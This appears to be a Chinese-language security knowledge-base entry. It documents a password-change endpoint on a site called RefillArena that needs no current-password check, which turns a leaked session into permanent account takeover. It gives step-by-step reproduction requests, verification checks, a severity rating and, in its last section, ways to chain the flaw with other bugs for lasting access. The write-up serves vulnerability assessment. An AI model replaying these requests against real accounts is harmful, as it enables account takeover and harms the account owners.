# RefillArena POST /api/users_settings：改密无当前口令复核 → 持会话即永久接管

## 1. 漏洞本质
`POST /api/users_settings` 只做两件事：认会话、把 `password` 字段写进库里。
**不校验当前口令、不校验 csrfToken、不发邮箱验证码、不发通知**。因此任何拿到
`__Secure-next-auth.session-token` 的人都能把该账号口令改成自己的，原主立即被登出且
再无法用自己的口令登入 —— 一次会话泄露（输出编码校验不当窃 Cookie / 共享终端未退出 /
代理或网关日志留存 Cookie / 会话固定）即升级为**永久账号接管**。

## 2. 前置条件
- 一个有效的 `__Secure-next-auth.session-token`（普通 `role:user` 账号即可，**不需要 admin**）
- 一个已知当前口令的账号 —— 仅用于 ① 通过 NextAuth credentials 换会话、② 事后用
  `/api/login` 当 oracle 证明口令真的落库。改密请求本身不带旧口令。
- HTTPS 直连（`__Secure-` 前缀 Cookie 只在 https 下发）；`--noproxy '*'` / `trust_env=False`，
  走中间代理会改写响应，是本类目标最常见的假阴性来源。
- 本目标 `otp` 二因子服务端从未强制（见 kb#996），所以只要口令正确就能拿到会话。

## 3. 请求链路（顺序即复现顺序）

### 3.0 取 csrf（只为登录取会话，改密步骤不使用它）
```
GET /api/auth/csrf
→ 200 {"csrfToken":"<值>"}
```

### 3.1 登录取会话
```
POST /api/auth/callback/credentials
Content-Type: application/x-www-form-urlencoded

csrfToken=<上一步>&email=<self-owned@example.com>&password=<REDACTED>&json=true&callbackUrl=https://<host>/en/account
→ 200，Set-Cookie: __Secure-next-auth.session-token=<会话>
GET /api/auth/session → 200 {"user":{"email":"...","role":"user"}}
```

### 3.2 核心动作：改密
```
POST /api/users_settings
Cookie: __Secure-next-auth.session-token=<会话>
Content-Type: application/json

{"password":"<NEW_PWD>","confirmpassword":"<NEW_PWD>"}
```
- 请求体里**没有** `oldPassword` / `currentPassword` / `password_old` 任何一项
- 请求体里**没有** `csrfToken`
- 响应：`HTTP 200 / 32B {"data":"User settings updated"}`

> ⚠ **这是兜底假成功串**：该 handler 对任意未知字段（17 组 email 变体、role/isAdmin/
> emailVerified/points/storeCredit/`__proto__`）也一律返回 `200 {"data":"User settings updated"}`。
> 只看状态码会得到一堆假阳性。**必须做 3.3 的 oracle 复核。**

### 3.3 三态 oracle 复核（判定是否真的改了）
```
POST /api/login   Content-Type: application/json
{"email":"<self-owned@example.com>","password":"<OLD_PWD>"}
→ 400 / 32B  {"message":"Password incorrect"}        ← 旧口令当场失效

{"email":"<self-owned@example.com>","password":"<NEW_PWD>"}
→ 200 / 262B {"message":"Logged in Successfully","user":{...,"emailVerified":false}}
                                                     ← 新口令立即生效，接管成立
```
`/api/login` 还有一个第三种回显 `Set a new Password`（50B），用于区分"账号存在但未设本地口令"，
所以三态长度基线（29B / 33B / 50B）要一起记，才能准确判读（见 kb#1012）。

### 3.4 阴性对照（必做，用来给漏洞定性）
```
匿名 POST /api/users_settings  {"password":"x","confirmpassword":"x"}
→ 401 {"error":"Unauthorized"}
```
说明缺口是**「已认证但无二次校验」**，不是「完全无鉴权」，两者定级完全不同。

### 3.5 方法面
```
OPTIONS /api/users_settings → 204, Allow: "OPTIONS, POST"
GET / PUT / PATCH           → 405 / 0B
```
写面只有 POST 一个入口，不存在需要绕过的 CSRF 校验分支。

## 4. 判据
成立需同时满足：
1. 带会话 + 仅 `{password,confirmpassword}` → 200 且 `{"data":"User settings updated"}`
2. 旧口令 `/api/login` → 400 `Password incorrect`（证明口令确被改写，不是假成功）
3. 新口令 `/api/login` → 200 `Logged in Successfully`（证明新口令可用、接管闭环）
4. 匿名同请求 → 401（证明依赖会话，不是无鉴权）

## 5. 写面边界（别过度声称）
- 只能改**会话所属账号自己**的口令，不能跨账号（`/api/users/order-details` 仍按会话 email 字面量判定）
- `email` / `newEmail` / `role` / `isAdmin` / `emailVerified` / `points` / `storeCredit` / `__proto__`
  全部被静默丢弃：回 200 兜底串，但 `/api/auth/session` 的 email/role/emailVerified 不变，
  admin 门 `/api/promo-codes`、`/api/customers`、`/api/analytics` 仍 401 → **拿不到提权**
- 响应头 `Access-Control-Allow-Origin: *` + `Allow-Credentials: true` 在浏览器侧属非法组合，
  **不构成本漏洞的跨站通道**（别把它写成 CSRF）
- 因此定级 medium：需要先有一个有效会话（非零凭据），且不能提权 / 不能跨账号读单；
  但它是"会话泄露 → 永久账号接管"的放大器，且缺二次门槛

## 6. 常见失败原因
| 现象 | 原因 |
|---|---|
| 一切请求 502/403/返回代理页 | 没加 `--noproxy '*'` / `trust_env=False`，走了本地代理 |
| 改密返回 200 但旧口令仍能登录 | 打到了别的主机/旧实例，或该字段被静默丢弃；用 `/api/login` 复核确认 |
| 401 Unauthorized | Cookie 名/前缀错（必须 `__Secure-next-auth.session-token`）、或会话已过期、或跨了 http |
| 只测了 200 就下结论 | 该接口对任意字段返回假成功串，必须走 oracle |
| 改密后自己的会话也被踢 | 目标若在改密时吊销会话，需要重新登录；不影响漏洞成立，只影响后续利用节奏 |

## 7. 利用延伸
本目标同时存在：
- `POST /api/mobile/auth method=register` 零验证码批量建号并签发 60 天 JWT（kb#933）
- NextAuth credentials 的 otp 二因子从未强制（kb#996）
- 订单域大量取码/读单面向（kb#848 / kb#947 / kb#959）
所以"拿到任一普通会话"在本站成本极低；配合本接口即形成
**自助建号 → 会话 → 改密固化 → 长期持有** 的稳定账号面。